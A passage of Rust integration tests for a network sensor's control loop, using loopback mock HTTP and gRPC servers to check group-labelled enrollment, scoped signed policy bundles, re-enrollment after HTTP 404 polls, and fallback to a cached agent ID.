                    break;
                };
                let seen_group = Arc::clone(&seen_group);
                let polls = Arc::clone(&polls);
                let aid = aid.clone();
                let boot_bundle = boot_bundle.clone();
                let wrong_bundle = wrong_bundle.clone();
                let svc_bundle = svc_bundle.clone();
                tokio::spawn(async move {
                    let mut raw = Vec::new();
                    let mut buf = [0u8; 4096];
                    let body_start = loop {
                        let Ok(n) = sock.read(&mut buf).await else {
                            return;
                        };
                        if n == 0 {
                            break raw.len();
                        }
                        raw.extend_from_slice(&buf[..n]);
                        if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                            let head = String::from_utf8_lossy(&raw[..pos]).into_owned();
                            let cl: usize = head
                                .lines()
                                .find_map(|l| {
                                    let (k, v) = l.split_once(':')?;
                                    k.trim()
                                        .eq_ignore_ascii_case("content-length")
                                        .then(|| v.trim().parse().ok())
                                        .flatten()
                                })
                                .unwrap_or(0);
                            if raw.len() >= pos + 4 + cl {
                                break pos + 4;
                            }
                        }
                    };
                    let head = String::from_utf8_lossy(&raw[..body_start.min(raw.len())]);
                    let path = head
                        .lines()
                        .next()
                        .unwrap_or("")
                        .split_whitespace()
                        .nth(1)
                        .unwrap_or("");
                    let body_bytes = raw.get(body_start..).unwrap_or(&[]);
                    let resp_body = match path {
                        "/v1/xdr/enroll" => {
                            if let Ok(req) = serde_json::from_slice::<HttpEnrollRequest>(body_bytes)
                            {
                                *seen_group.lock().unwrap() = req.labels.get("group").cloned();
                            }
                            serde_json::to_vec(&HttpEnrollResponse {
                                agent_id: aid,
                                poll_interval_secs: Some(1),
                                command_signer_hex: None,
                                trust_rotation_dsse: None,
                                config_bundle_dsse: None,
                                policy_bundle_dsse: None,
                                release_manifest_dsse: None,
                                app_policy_bundle_dsse: None,
                                network_policy_bundle_dsse: Some(boot_bundle),
                                workload_isolated: false,
                            })
                            .unwrap()
                        }
                        "/v1/xdr/poll" => {
                            let n = polls.fetch_add(1, Ordering::SeqCst);
                            let pol = match n {
                                0 => Some(wrong_bundle),
                                1 => Some(svc_bundle),
                                _ => None,
                            };
                            serde_json::to_vec(&HttpPollResponse {
                                next_poll_secs: Some(1),
                                trust_rotation_dsse: None,
                                config_bundle_dsse: None,
                                policy_bundle_dsse: None,
                                release_manifest_dsse: None,
                                app_policy_bundle_dsse: None,
                                network_policy_bundle_dsse: pol,
                                workload_isolated: None,
                                commands: Vec::new(),
                            })
                            .unwrap()
                        }
                        _ => b"{}".to_vec(),
                    };
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        resp_body.len()
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                    let _ = sock.write_all(&resp_body).await;
                });
            }
        }
    });

    // 2. Mock gRPC server recording RegisterRequest.labels["group"] and sending scoped bundles.
    struct ScopedGroupGrpcServer {
        agent_id: String,
        seen_group: Arc<Mutex<Option<String>>>,
        bootstrap_bundle: DsseEnvelope,
        stream_bundles: Vec<DsseEnvelope>,
    }
    #[tonic::async_trait]
    impl AgentService for ScopedGroupGrpcServer {
        async fn register(
            &self,
            request: tonic::Request<RegisterRequest>,
        ) -> Result<tonic::Response<RegisterResponse>, tonic::Status> {
            *self.seen_group.lock().unwrap() = request.into_inner().labels.get("group").cloned();
            Ok(tonic::Response::new(RegisterResponse {
                agent_id: self.agent_id.clone(),
                network_policy_bundle_dsse: Some(self.bootstrap_bundle.clone()),
                ..Default::default()
            }))
        }
        async fn report_health(
            &self,
            _request: tonic::Request<HealthRequest>,
        ) -> Result<tonic::Response<HealthAck>, tonic::Status> {
            Ok(tonic::Response::new(HealthAck::default()))
        }
        type CommandsStream =
            Pin<Box<dyn Stream<Item = Result<DsseEnvelope, tonic::Status>> + Send + 'static>>;
        async fn commands(
            &self,
            _request: tonic::Request<tonic::Streaming<CommandResult>>,
        ) -> Result<tonic::Response<Self::CommandsStream>, tonic::Status> {
            let (tx, rx) = tokio::sync::mpsc::channel(8);
            for env in &self.stream_bundles {
                let _ = tx.send(Ok(env.clone())).await;
            }
            tokio::spawn(async move {
                tokio::time::sleep(Duration::from_secs(30)).await;
                drop(tx);
            });
            Ok(tonic::Response::new(Box::pin(ReceiverStream::new(rx))))
        }
        async fn report_command_result(
            &self,
            request: tonic::Request<CommandResult>,
        ) -> Result<tonic::Response<CommandResultAck>, tonic::Status> {
            Ok(tonic::Response::new(CommandResultAck {
                command_id: request.into_inner().command_id,
            }))
        }
        type DownloadAgentStream =
            Pin<Box<dyn Stream<Item = Result<AgentChunk, tonic::Status>> + Send + 'static>>;
        async fn download_agent(
            &self,
            _request: tonic::Request<DownloadRequest>,
        ) -> Result<tonic::Response<Self::DownloadAgentStream>, tonic::Status> {
            Err(tonic::Status::unimplemented("unused"))
        }
    }

    let grpc_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let grpc_addr = grpc_listener.local_addr().unwrap();
    let grpc_seen_group = Arc::new(Mutex::new(None::<String>));
    let grpc_srv = tokio::spawn({
        let seen_group = Arc::clone(&grpc_seen_group);
        let agent_id = grpc_agent_id.clone();
        let bootstrap_bundle = v2_group_ok.clone();
        let stream_bundles = vec![v3_group_wrong.clone(), v4_service_rejected.clone()];
        async move {
            let _ = tonic::transport::Server::builder()
                .add_service(AgentServiceServer::new(ScopedGroupGrpcServer {
                    agent_id,
                    seen_group,
                    bootstrap_bundle,
                    stream_bundles,
                }))
                .serve_with_incoming(TcpListenerStream::new(grpc_listener))
                .await;
        }
    });

    let mk_ctx = |tmp: &TempDir, endpoint: String| {
        let health = SensorHealth::new();
        let queue =
            SpoolQueue::open(&tmp.0.join("spool"), 4 * 1024 * 1024, Arc::clone(&health)).unwrap();
        let policy_path = tmp.0.join("network-policy.dsse.json");
        let policy_mgr =
            PolicyManager::new_with_group(policy_path.clone(), 0, Some("dmz-net".to_string()))
                .unwrap();
        let ring = PcapRing::open(&tmp.0.join("pcap-ring"), 256 * 1024, 64 * 1024).unwrap();
        let vault = CarvedVault::open(&tmp.0.join("carved"), 256 * 1024).unwrap();
        let forensics = ForensicsManager::new(
            ring,
            vault,
            tmp.0.join("staging"),
            UploadSecurityPolicy::local_test_loopback(),
        )
        .unwrap();
        let shared = Arc::new(ArcSwap::from_pointee("unregistered".to_string()));
        let ctx = ControlLoopContext {
            endpoint,
            agent_id: Arc::clone(&shared),
            queue,
            trust: Arc::new(Mutex::new(trust.clone())),
            policy_mgr: Arc::clone(&policy_mgr),
            forensics,
            health,
            keepalive_interval_secs: 1,
        };
        (ctx, policy_mgr, policy_path)
    };

    let (http_ctx, http_mgr, http_policy_path) = mk_ctx(&tmp_http, format!("http://{http_addr}"));
    let (grpc_ctx, grpc_mgr, grpc_policy_path) = mk_ctx(&tmp_grpc, format!("http://{grpc_addr}"));

    let (stop_tx, stop_rx_http) = tokio::sync::watch::channel(false);
    let stop_rx_grpc = stop_tx.subscribe();
    let http_task = tokio::spawn(run_https_json_control_loop(http_ctx, stop_rx_http));
    let grpc_task = tokio::spawn(run_grpc_control_loop(grpc_ctx, stop_rx_grpc));

    let deadline = Instant::now() + Duration::from_secs(6);
    while Instant::now() < deadline {
        if http_mgr.applied_version() == 2
            && grpc_mgr.applied_version() == 2
            && http_polls.load(Ordering::SeqCst) >= 2
        {
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    tokio::time::sleep(Duration::from_millis(200)).await;

    assert_eq!(
        http_seen_group.lock().unwrap().as_deref(),
        Some("dmz-net"),
        "HttpEnrollRequest must carry labels[\"group\"] = \"dmz-net\""
    );
    assert_eq!(
        grpc_seen_group.lock().unwrap().as_deref(),
        Some("dmz-net"),
        "RegisterRequest must carry labels[\"group\"] = \"dmz-net\""
    );
    // Matching group:dmz-net v2 applied; mismatched group:other v3 and service:foo v4 rejected!
    assert_eq!(http_mgr.applied_version(), 2);
    assert_eq!(grpc_mgr.applied_version(), 2);

    // Cold-boot reload with agent_id = None ("") must accept the persisted group:dmz-net bundle!
    for persisted in [&http_policy_path, &grpc_policy_path] {
        let cold_mgr =
            PolicyManager::new_with_group(persisted.clone(), 0, Some("dmz-net".to_string()))
                .unwrap();
        let cold_health = SensorHealth::new();
        assert!(
            cold_mgr
                .restore_on_boot(&trust, None, ControlMode::Grpc, None, &cold_health)
                .is_none(),
            "cold boot with agent_id=\"\" must restore persisted group:dmz-net bundle"
        );
        assert_eq!(cold_mgr.applied_version(), 2);
    }

    let _ = stop_tx.send(true);
    let _ = tokio::time::timeout(Duration::from_secs(3), http_task).await;
    let _ = tokio::time::timeout(Duration::from_secs(3), grpc_task).await;
    http_srv.abort();
    grpc_srv.abort();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn https_json_restarts_with_cached_session_enrolls_xdr_group_reenrolls_on_poll_404_and_falls_back_on_404_405()
 {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use xdr_ndr_sensor::control::run_https_json_control_loop;
    use xdr_proto::{HttpEnrollRequest, HttpPollRequest};

    let pol_sk = SigningKey::from_bytes(&[0x73u8; 32]);
    let trust = TrustState {
        policy_signer: Some(RoleKey {
            pubkey: pol_sk.verifying_key().to_bytes(),
            key_epoch: 1,
            min_valid_key_epoch: 1,
        }),
        ..TrustState::default()
    };

    // -----------------------------------------------------------------------
    // Part A: Pre-existing cached Spool::session() UUID + newly configured
    //         XDR_GROUP still calls POST /v1/xdr/enroll on startup AND
    //         seamlessly re-enrolls when /v1/xdr/poll later returns HTTP 404.
    // -----------------------------------------------------------------------
    let tmp_restart = TempDir::new("ndr-http-restart-reenroll");
    let cached_id = uuid::Uuid::new_v4().to_string();
    let reenrolled_id = uuid::Uuid::new_v4().to_string();
    assert_ne!(cached_id, reenrolled_id);

    let v2_group = sign_network_policy_bundle(
        &pol_sk,
        "group:dmz-edge",
        &NetSecPolicy {
            policy_version: 2,
            ..NetSecPolicy::default()
        },
        1,
    );
    let v3_group = sign_network_policy_bundle(
        &pol_sk,
        "group:dmz-edge",
        &NetSecPolicy {
            policy_version: 3,
            ..NetSecPolicy::default()
        },
        1,
    );

    let health = SensorHealth::new();
    let queue = SpoolQueue::open(
        &tmp_restart.0.join("spool"),
        4 * 1024 * 1024,
        Arc::clone(&health),
    )
    .unwrap();
    // Pre-seed cached session UUID as if the sensor previously enrolled before restart.
    queue
        .with_spool(|s| {
            s.save_session(&RegisterResponse {
                agent_id: cached_id.clone(),
                ..Default::default()
            })
        })
        .unwrap();

    let policy_mgr = PolicyManager::new_with_group(
        tmp_restart.0.join("network-policy.dsse.json"),
        0,
        Some("dmz-edge".to_string()),
    )
    .unwrap();
    let ring = PcapRing::open(&tmp_restart.0.join("pcap-ring"), 256 * 1024, 64 * 1024).unwrap();
    let vault = CarvedVault::open(&tmp_restart.0.join("carved"), 256 * 1024).unwrap();
    let forensics = ForensicsManager::new(
        ring,
        vault,
        tmp_restart.0.join("staging"),
        UploadSecurityPolicy::local_test_loopback(),
    )
    .unwrap();

    let enroll_groups = Arc::new(Mutex::new(Vec::<Option<String>>::new()));
    let polled_agent_ids = Arc::new(Mutex::new(Vec::<String>::new()));
    let enroll_calls = Arc::new(AtomicU64::new(0));
    let poll_calls = Arc::new(AtomicU64::new(0));

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv = tokio::spawn({
        let enroll_groups = Arc::clone(&enroll_groups);
        let polled_agent_ids = Arc::clone(&polled_agent_ids);
        let enroll_calls = Arc::clone(&enroll_calls);
        let poll_calls = Arc::clone(&poll_calls);
        let id1 = cached_id.clone();
        let id2 = reenrolled_id.clone();
        let b2 = DsseDoc::from_pb(&v2_group);
        let b3 = DsseDoc::from_pb(&v3_group);
        async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else {
                    break;
                };
                let enroll_groups = Arc::clone(&enroll_groups);
                let polled_agent_ids = Arc::clone(&polled_agent_ids);
                let enroll_calls = Arc::clone(&enroll_calls);
                let poll_calls = Arc::clone(&poll_calls);
                let id1 = id1.clone();
                let id2 = id2.clone();
                let b2 = b2.clone();
                let b3 = b3.clone();
                tokio::spawn(async move {
                    let mut raw = Vec::new();
                    let mut buf = [0u8; 4096];
                    let body_start = loop {
                        let Ok(n) = sock.read(&mut buf).await else {
                            return;
                        };
                        if n == 0 {
                            break raw.len();
                        }
                        raw.extend_from_slice(&buf[..n]);
                        if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                            let head = String::from_utf8_lossy(&raw[..pos]).into_owned();
                            let cl: usize = head
                                .lines()
                                .find_map(|l| {
                                    let (k, v) = l.split_once(':')?;
                                    k.trim()
                                        .eq_ignore_ascii_case("content-length")
                                        .then(|| v.trim().parse().ok())
                                        .flatten()
                                })
                                .unwrap_or(0);
                            if raw.len() >= pos + 4 + cl {
                                break pos + 4;
                            }
                        }
                    };
                    let head = String::from_utf8_lossy(&raw[..body_start.min(raw.len())]);
                    let path = head
                        .lines()
                        .next()
                        .unwrap_or("")
                        .split_whitespace()
                        .nth(1)
                        .unwrap_or("");
                    let body_bytes = raw.get(body_start..).unwrap_or(&[]);

                    let (status_line, resp_body) = match path {
                        "/v1/xdr/enroll" => {
                            let grp = serde_json::from_slice::<HttpEnrollRequest>(body_bytes)
                                .ok()
                                .and_then(|r| r.labels.get("group").cloned());
                            enroll_groups.lock().unwrap().push(grp);
                            let idx = enroll_calls.fetch_add(1, Ordering::SeqCst);
                            let (aid, bundle) = if idx == 0 { (id1, b2) } else { (id2, b3) };
                            (
                                "200 OK",
                                serde_json::to_vec(&HttpEnrollResponse {
                                    agent_id: aid,
                                    poll_interval_secs: Some(1),
                                    command_signer_hex: None,
                                    trust_rotation_dsse: None,
                                    config_bundle_dsse: None,
                                    policy_bundle_dsse: None,
                                    release_manifest_dsse: None,
                                    app_policy_bundle_dsse: None,
                                    network_policy_bundle_dsse: Some(bundle),
                                    workload_isolated: false,
                                })
                                .unwrap(),
                            )
                        }
                        "/v1/xdr/poll" => {
                            if let Ok(req) = serde_json::from_slice::<HttpPollRequest>(body_bytes) {
                                polled_agent_ids.lock().unwrap().push(req.agent_id);
                            }
                            let idx = poll_calls.fetch_add(1, Ordering::SeqCst);
                            if idx == 1 {
                                // Simulate xdr-master restart losing volatile session state.
                                ("404 Not Found", br#"{"error":"unknown agent"}"#.to_vec())
                            } else {
                                (
                                    "200 OK",
                                    serde_json::to_vec(&HttpPollResponse {
                                        next_poll_secs: Some(if idx == 0 { 1 } else { 30 }),
                                        trust_rotation_dsse: None,
                                        config_bundle_dsse: None,
                                        policy_bundle_dsse: None,
                                        release_manifest_dsse: None,
                                        app_policy_bundle_dsse: None,
                                        network_policy_bundle_dsse: None,
                                        workload_isolated: None,
                                        commands: Vec::new(),
                                    })
                                    .unwrap(),
                                )
                            }
                        }
                        _ => ("200 OK", b"{}".to_vec()),
                    };
                    let resp = format!(
                        "HTTP/1.1 {status_line}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        resp_body.len()
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                    let _ = sock.write_all(&resp_body).await;
                });
            }
        }
    });

    let shared_agent_id = Arc::new(ArcSwap::from_pointee("unregistered".to_string()));
    let (stop_tx, stop_rx) = tokio::sync::watch::channel(false);
    let ctrl_task = tokio::spawn(run_https_json_control_loop(
        ControlLoopContext {
            endpoint: format!("http://{addr}"),
            agent_id: Arc::clone(&shared_agent_id),
            queue: queue.clone(),
            trust: Arc::new(Mutex::new(trust.clone())),
            policy_mgr: Arc::clone(&policy_mgr),
            forensics,
            health,
            keepalive_interval_secs: 1,
        },
        stop_rx,
    ));

    let deadline = Instant::now() + Duration::from_secs(6);
    while Instant::now() < deadline {
        if enroll_calls.load(Ordering::SeqCst) >= 2
            && poll_calls.load(Ordering::SeqCst) >= 3
            && policy_mgr.applied_version() == 3
        {
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }

    let _ = stop_tx.send(true);
    let _ = tokio::time::timeout(Duration::from_secs(3), ctrl_task).await;
    srv.abort();

    let recorded_groups = enroll_groups.lock().unwrap().clone();
    assert!(
        recorded_groups.len() >= 2,
        "expected startup enroll (with cached UUID) + poll-404 re-enroll, got {recorded_groups:?}"
    );
    assert_eq!(recorded_groups[0].as_deref(), Some("dmz-edge"));
    assert_eq!(recorded_groups[1].as_deref(), Some("dmz-edge"));
    assert_eq!(policy_mgr.applied_version(), 3);
    assert_eq!(shared_agent_id.load().as_str(), reenrolled_id.as_str());
    assert_eq!(
        queue
            .with_spool(|s| s.session())
            .unwrap()
            .map(|s| s.agent_id)
            .as_deref(),
        Some(reenrolled_id.as_str())
    );
    let polls = polled_agent_ids.lock().unwrap().clone();
    assert!(
        polls.len() >= 3 && polls[0] == cached_id && polls.last() == Some(&reenrolled_id),
        "expected poll transitions from {cached_id} to {reenrolled_id}, got {polls:?}"
    );

    // -----------------------------------------------------------------------
    // Part B: Legacy/minimal control plane returning HTTP 404 or 405 on
    //         /v1/xdr/enroll falls back cleanly to validated cached UUID.
    // -----------------------------------------------------------------------
    for (tag, enroll_status) in [("404", "404 Not Found"), ("405", "405 Method Not Allowed")] {
        let tmp_fb = TempDir::new(&format!("ndr-http-fallback-{tag}"));
        let fb_cached_id = uuid::Uuid::new_v4().to_string();
        let fb_health = SensorHealth::new();
        let fb_queue = SpoolQueue::open(
            &tmp_fb.0.join("spool"),
            4 * 1024 * 1024,
            Arc::clone(&fb_health),
        )
        .unwrap();
        fb_queue
            .with_spool(|s| {
                s.save_session(&RegisterResponse {
                    agent_id: fb_cached_id.clone(),
                    ..Default::default()
                })
            })
            .unwrap();

        let fb_policy_mgr = PolicyManager::new_with_group(
            tmp_fb.0.join("network-policy.dsse.json"),
            0,
            Some("dmz-legacy".to_string()),
        )
        .unwrap();
        let fb_ring = PcapRing::open(&tmp_fb.0.join("pcap-ring"), 256 * 1024, 64 * 1024).unwrap();
        let fb_vault = CarvedVault::open(&tmp_fb.0.join("carved"), 256 * 1024).unwrap();
        let fb_forensics = ForensicsManager::new(
            fb_ring,
            fb_vault,
            tmp_fb.0.join("staging"),
            UploadSecurityPolicy::local_test_loopback(),
        )
        .unwrap();

        let fb_enroll_seen = Arc::new(Mutex::new(None::<Option<String>>));
        let fb_poll_agent = Arc::new(Mutex::new(None::<String>));

        let fb_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let fb_addr = fb_listener.local_addr().unwrap();
        let fb_srv = tokio::spawn({
            let enroll_seen = Arc::clone(&fb_enroll_seen);
            let poll_agent = Arc::clone(&fb_poll_agent);
            async move {
                loop {
                    let Ok((mut sock, _)) = fb_listener.accept().await else {
                        break;
                    };
                    let enroll_seen = Arc::clone(&enroll_seen);
                    let poll_agent = Arc::clone(&poll_agent);
                    tokio::spawn(async move {
                        let mut raw = Vec::new();
                        let mut buf = [0u8; 4096];
                        let body_start = loop {
                            let Ok(n) = sock.read(&mut buf).await else {
                                return;
                            };
                            if n == 0 {
                                break raw.len();
                            }
                            raw.extend_from_slice(&buf[..n]);
                            if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                                let head = String::from_utf8_lossy(&raw[..pos]).into_owned();
                                let cl: usize = head
                                    .lines()
                                    .find_map(|l| {
                                        let (k, v) = l.split_once(':')?;
                                        k.trim()
                                            .eq_ignore_ascii_case("content-length")
                                            .then(|| v.trim().parse().ok())
                                            .flatten()
                                    })
                                    .unwrap_or(0);
                                if raw.len() >= pos + 4 + cl {
                                    break pos + 4;
                                }
                            }
                        };
                        let head = String::from_utf8_lossy(&raw[..body_start.min(raw.len())]);
                        let path = head
                            .lines()
                            .next()
                            .unwrap_or("")
                            .split_whitespace()
                            .nth(1)
                            .unwrap_or("");
                        let body_bytes = raw.get(body_start..).unwrap_or(&[]);

                        let (status_line, resp_body) = match path {
                            "/v1/xdr/enroll" => {
                                let grp = serde_json::from_slice::<HttpEnrollRequest>(body_bytes)
                                    .ok()
                                    .and_then(|r| r.labels.get("group").cloned());
                                *enroll_seen.lock().unwrap() = Some(grp);
                                (enroll_status, br#"{"error":"not supported"}"#.to_vec())
                            }
                            "/v1/xdr/poll" => {
                                if let Ok(req) =
                                    serde_json::from_slice::<HttpPollRequest>(body_bytes)
                                {
                                    *poll_agent.lock().unwrap() = Some(req.agent_id);
                                }
                                (
                                    "200 OK",
                                    serde_json::to_vec(&HttpPollResponse {
                                        next_poll_secs: Some(30),
                                        trust_rotation_dsse: None,
                                        config_bundle_dsse: None,
                                        policy_bundle_dsse: None,
                                        release_manifest_dsse: None,
                                        app_policy_bundle_dsse: None,
                                        network_policy_bundle_dsse: None,
                                        workload_isolated: None,
                                        commands: Vec::new(),
                                    })
                                    .unwrap(),
                                )
                            }
                            _ => ("200 OK", b"{}".to_vec()),
                        };
                        let resp = format!(
                            "HTTP/1.1 {status_line}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                            resp_body.len()
                        );
                        let _ = sock.write_all(resp.as_bytes()).await;
                        let _ = sock.write_all(&resp_body).await;
                    });
                }
            }
        });

        let fb_shared = Arc::new(ArcSwap::from_pointee("unregistered".to_string()));
        let (fb_stop_tx, fb_stop_rx) = tokio::sync::watch::channel(false);
        let fb_task = tokio::spawn(run_https_json_control_loop(
            ControlLoopContext {
                endpoint: format!("http://{fb_addr}"),
                agent_id: Arc::clone(&fb_shared),
                queue: fb_queue,
                trust: Arc::new(Mutex::new(trust.clone())),
                policy_mgr: fb_policy_mgr,
                forensics: fb_forensics,
                health: fb_health,
                keepalive_interval_secs: 30,
            },
            fb_stop_rx,
        ));

        let fb_deadline = Instant::now() + Duration::from_secs(4);
        while Instant::now() < fb_deadline {
            if fb_poll_agent.lock().unwrap().is_some() {
                break;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }

        let _ = fb_stop_tx.send(true);
        let _ = tokio::time::timeout(Duration::from_secs(3), fb_task).await;
        fb_srv.abort();

        assert_eq!(
            fb_enroll_seen
                .lock()
                .unwrap()
                .as_ref()
                .and_then(|g| g.as_deref()),
            Some("dmz-legacy"),
            "HTTP {tag} fallback must still attempt /v1/xdr/enroll with labels[\"group\"] first"
        );
        assert_eq!(
            fb_poll_agent.lock().unwrap().as_deref(),
            Some(fb_cached_id.as_str()),
            "HTTP {tag} from /v1/xdr/enroll must fall back cleanly to cached canonical UUID"
        );
        assert_eq!(fb_shared.load().as_str(), fb_cached_id.as_str());
    }
}
